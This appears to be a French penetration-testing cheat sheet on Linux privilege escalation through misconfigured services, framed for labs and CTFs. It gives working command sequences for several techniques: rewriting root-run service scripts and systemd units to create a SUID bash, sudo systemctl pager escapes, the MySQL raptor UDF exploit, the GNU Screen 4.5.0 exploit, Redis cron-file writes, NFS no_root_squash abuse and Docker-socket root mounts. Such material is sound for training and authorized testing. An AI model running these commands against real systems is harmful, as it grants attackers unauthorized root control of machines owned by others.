# Services / Processus & Services Système — Linux PrivEsc

> Les services tournent souvent en `root`. Un service mal configuré, un binaire modifiable, une unit systemd writable, ou un service local vulnérable peut donner une élévation.

## 1. Énumération

```bash
# Processus
ps aux
ps -ef --forest
ps aux | grep root

# Services systemd
systemctl list-units --type=service --state=running 2>/dev/null
systemctl list-unit-files --type=service 2>/dev/null
systemctl cat <service> 2>/dev/null

# SysV/init
service --status-all 2>/dev/null
ls -la /etc/init.d/ 2>/dev/null

# Ports locaux (services internes)
ss -tunlp
netstat -tunlp 2>/dev/null

# Fichiers de service writable ?
find /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system -writable 2>/dev/null
ls -la /etc/systemd/system/*.service 2>/dev/null

# Binaire exécuté par un service
systemctl show -p ExecStart <service> 2>/dev/null
```

À chercher :
- service root qui exécute un script/binaire writable
- unit file `.service` writable
- dossier du binaire writable (remplacement)
- service interne écoutant sur `127.0.0.1` avec creds faibles / RCE
- versions vulnérables (MySQL UDF, screen, etc.)

## 2. Schéma

```
Service root
  │
  ├─ ExecStart pointe vers script/binaire WRITABLE ──> remplacer -> root
  ├─ fichier .service WRITABLE ──────────────────────> modifier ExecStart -> root
  ├─ variables/config du service writables ──────────> hijack (LD_PRELOAD, conf)
  ├─ service interne vulnérable (127.0.0.1) ─────────> RCE local -> root
  ├─ outil/service version vulnérable (screen, mysql) > exploit local
  └─ sudo sur systemctl/service ─────────────────────> GTFOBins / edit service
```

## 3. Cas A — Binaire/script de service writable

### Exemple
```bash
$ systemctl cat backup.service
[Service]
ExecStart=/opt/backup/backup.sh
User=root

$ ls -la /opt/backup/backup.sh
-rwxrwxr-x 1 dev dev 120 ... /opt/backup/backup.sh
```

Exploitation :
```bash
cat > /opt/backup/backup.sh << 'SH'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
SH
# attendre redémarrage / timer / ou déclencher si autorisé
```

Si tu peux redémarrer le service (sudo ou permissions polkit) :
```bash
sudo systemctl restart backup.service
# ou
systemctl restart backup.service
```

## 4. Cas B — Unit file systemd writable

### Exemple
```bash
$ find /etc/systemd/system -writable -type f 2>/dev/null
/etc/systemd/system/dev.service

$ cat /etc/systemd/system/dev.service
[Unit]
Description=Dev

[Service]
Type=simple
User=root
ExecStart=/usr/bin/python3 /opt/app/app.py

[Install]
WantedBy=multi-user.target
```

Si writable :
```bash
# Modifier ExecStart
sed -i 's|^ExecStart=.*|ExecStart=/bin/bash -c "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"|' /etc/systemd/system/dev.service

# Si tu peux reload/restart
systemctl daemon-reload
systemctl restart dev.service
```

Si tu ne peux pas restart directement, attends un reboot/timer, ou cherche un chemin sudo autorisé.

## 5. Cas C — `sudo systemctl` / `sudo service` (GTFOBins)

Très fréquent en CTF.

```bash
$ sudo -l
(root) NOPASSWD: /bin/systemctl status myapp.service
```

Exploitation via pager :
```bash
sudo systemctl status myapp.service
!sh
# ou !/bin/bash
```

Si sudo autorise `systemctl start/stop/restart` sur une unit que tu contrôles :
```bash
# créer/abuser d'une unit qui lance un shell
sudo systemctl daemon-reload   # parfois non nécessaire
```

Avec `sudo service` :
```bash
sudo service ../../bin/sh
# selon implémentation (ancienne) peut exécuter le chemin
```

Voir GTFOBins : `systemctl`, `service`, `journalctl`.

## 6. Cas D — MySQL running as root (UDF) — classique

### Contexte réel (vieux labs, Metasploitable-like, certaines PG/THM)
Si MySQL tourne en root et tu as les creds (souvent trouvés dans web config) :

```bash
mysql -u root -p
# password depuis /var/www/html/wp-config.php, config.php, .env, etc.
```

Exploitation UDF (User Defined Function) :
```sql
-- Vérifier
select @@version;
show variables like '%plugin%';

-- Si plugin dir writable/accessible (ancien MySQL)
use mysql;
create table foo(line blob);
insert into foo values(load_file('/usr/share/mysql/udf/raptor_udf2.so')); -- ou upload
select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so';
create function do_system returns integer soname 'raptor_udf2.so';
select do_system('cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash');
```

Méthode plus simple avec `raptor_udf2.c` (Exploit-DB 1518) :
```bash
searchsploit mysql udf
# compiler la .so adaptée
gcc -g -c raptor_udf2.c -fPIC
gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
```

> Dépend fortement de la version MySQL/MariaDB, `secure_file_priv`, plugin dir. Très "old school" mais réel en labs.

## 7. Cas E — Screen 4.5.0 (CVE-2017-5618) / services liés

### Détection
```bash
screen --version
# Screen version 4.05.00 (GNU) 10-Dec-16  -> vulnérable (4.5.0)
ls -la /usr/bin/screen-4.5.0
```

Exploit public (Exploit-DB 41154) :
```bash
# PoC: crée un écran qui charge une lib via ld.so.preload abuse
searchsploit -m linux/local/41154.sh
bash 41154.sh
```

Le PoC exploite une mauvaise gestion des permissions/logfile dans cette version pour obtenir root. Vu en labs/CTF.

## 8. Cas F — Services locaux exposés sur localhost

### Énumération
```bash
ss -tunlp
# exemple:
# 127.0.0.1:3306  mysql
# 127.0.0.1:6379  redis
# 127.0.0.1:8080  python/app java
# 127.0.0.1:8000  gunicorn
```

### Exemples

**Redis local sans auth** (si tournant en root, ancien comportement) :
```bash
redis-cli -h 127.0.0.1
CONFIG SET dir /var/spool/cron/
CONFIG SET dbfilename root
SET payload "\n* * * * * cp /bin/bash /tmp/rb && chmod +s /tmp/rb\n"
SAVE
```
(Technique dépend version/config; moderne Redis est durci.)

**Service web interne** :
```bash
curl -s http://127.0.0.1:8080/
# panel admin, upload, API sans auth -> RCE
# si service tourne en root, RCE = root
```

**MySQL/Postgres local** : creds trouvées dans configs -> dump creds/hashes, ou UDF si root.

## 9. Cas G — NFS service mal configuré (`no_root_squash`)

Côté service (export) :
```bash
cat /etc/exports
# /srv/share *(rw,no_root_squash,insecure)
```

Impact : un client mountant le partage peut créer des fichiers owned root (y compris SUID). Voir aussi la fiche `Writable files.md` / concept NFS.

Exploitation côté attaquant (machine avec root local) :
```bash
mkdir /mnt/nfs
mount -t nfs TARGET:/srv/share /mnt/nfs
cp /bin/bash /mnt/nfs/bash
chmod +s /mnt/nfs/bash
```
Sur la cible :
```bash
/srv/share/bash -p
```

## 10. Cas H — Docker service (daemon accessible)

Si l'utilisateur est dans le groupe `docker` ou le socket est writable :
```bash
ls -la /var/run/docker.sock
# srw-rw---- 1 root docker ...
id
```

Exploitation :
```bash
docker images
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# ou sans image interactive: créer un container qui pose un SUID bash
docker run -v /:/mnt --rm alpine sh -c 'cp /bin/bash /mnt/tmp/rootbash && chmod +s /mnt/tmp/rootbash'
/tmp/rootbash -p
```

## 11. Erreurs fréquentes

- Oublier `ss -tunlp` (services localhost = mine d'or).
- Voir un process root mais ne pas vérifier qui contrôle son binaire/config.
- Ne pas vérifier les permissions des unit files systemd.
- Lancer un exploit MySQL UDF sans vérifier `secure_file_priv` / plugin dir.

## 12. Checklist

```text
[ ] ps aux / services systemd running
[ ] systemctl cat <service> pour les services root intéressants
[ ] ExecStart/ExecStartPre cible writable ?
[ ] Unit file writable ?
[ ] Ports locaux (ss -tunlp) -> quoi tourne en root ?
[ ] Creds pour services locaux (mysql/redis/web)
[ ] Versions: screen, sudo, polkit, mysql
[ ] docker.sock accessible / groupe docker ?
[ ] NFS exports (no_root_squash) ?
```

## Références
- https://gtfobins.github.io/ (systemctl, service, journalctl)
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#services
- Exploit-DB 1518 (MySQL UDF raptor)
- Exploit-DB 41154 (GNU Screen 4.5.0)
- https://www.hacktricks.wiki/en/linux-hardening/privilege-escalation/docker-security/index.html
